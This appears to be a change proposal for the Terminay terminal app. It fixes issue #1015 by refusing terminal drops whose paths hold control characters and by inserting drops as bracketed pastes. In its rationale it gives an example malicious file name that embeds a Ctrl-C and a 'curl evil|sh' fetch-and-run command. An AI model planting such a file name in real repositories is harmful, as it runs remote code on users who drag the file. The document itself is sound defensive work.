## Why

A file whose name holds a control character can run commands when a user drags it into a terminal, with no click beyond the drop. Cloning a repository with a file named `a<ETX>curl evil|sh<CR>` and dragging it from the Explorer sends `'…/a`, then Ctrl-C aborts the line and the rest runs as a command (issue #1015).

The drop's quoting escapes only quote characters, and the quoted text is written straight to the terminal's input, not pasted, so a shell with bracketed paste cannot tell it apart from typing. Dropping a path into a field already ignores control characters in Terminay path data and dropped text, and an upload refuses file names that hold them; a terminal drop does neither.

## What Changes

- A terminal drop whose path or text contains a C0 control character (U+0000–U+001F) or DEL (U+007F) is refused: nothing is inserted, the drop is still claimed so the browser does not open it, and the terminal shows a failure line. This covers Terminay path data, a portable path dropped as text, host-resolved native file paths (one bad path refuses the whole drop), Explorer file-tree drags, and the server paths an upload returns.
- Every accepted terminal drop is inserted as a paste, the route a clipboard paste takes, so it is bracketed when the program has turned bracketed paste on.
- Dropped plain text is trimmed of surrounding whitespace before it is read as a path, as a field drop already does, so a dragged line ending in a newline still inserts its path.

## Capabilities

### New Capabilities

None.

### Modified Capabilities

- `terminal-workspace`: adds a requirement that terminal drops refuse control characters and arrive as a paste.

## Impact

- `src/components/terminalDropInteraction.ts`: drop text resolution distinguishes a refused drop from no drop, and the upload result is checked.
- `src/components/TerminalPanel.tsx`: `handleDrop` and `handleExplorerPathDrop` paste through `terminal.paste` and report a refused drop.
- `scripts/terminal-drop-interaction.test.mjs` and `src/components/terminalDropInteraction.test.ts`: regression tests for #1015.
- No protocol, server or Electron change. Clipboard paste is unchanged.
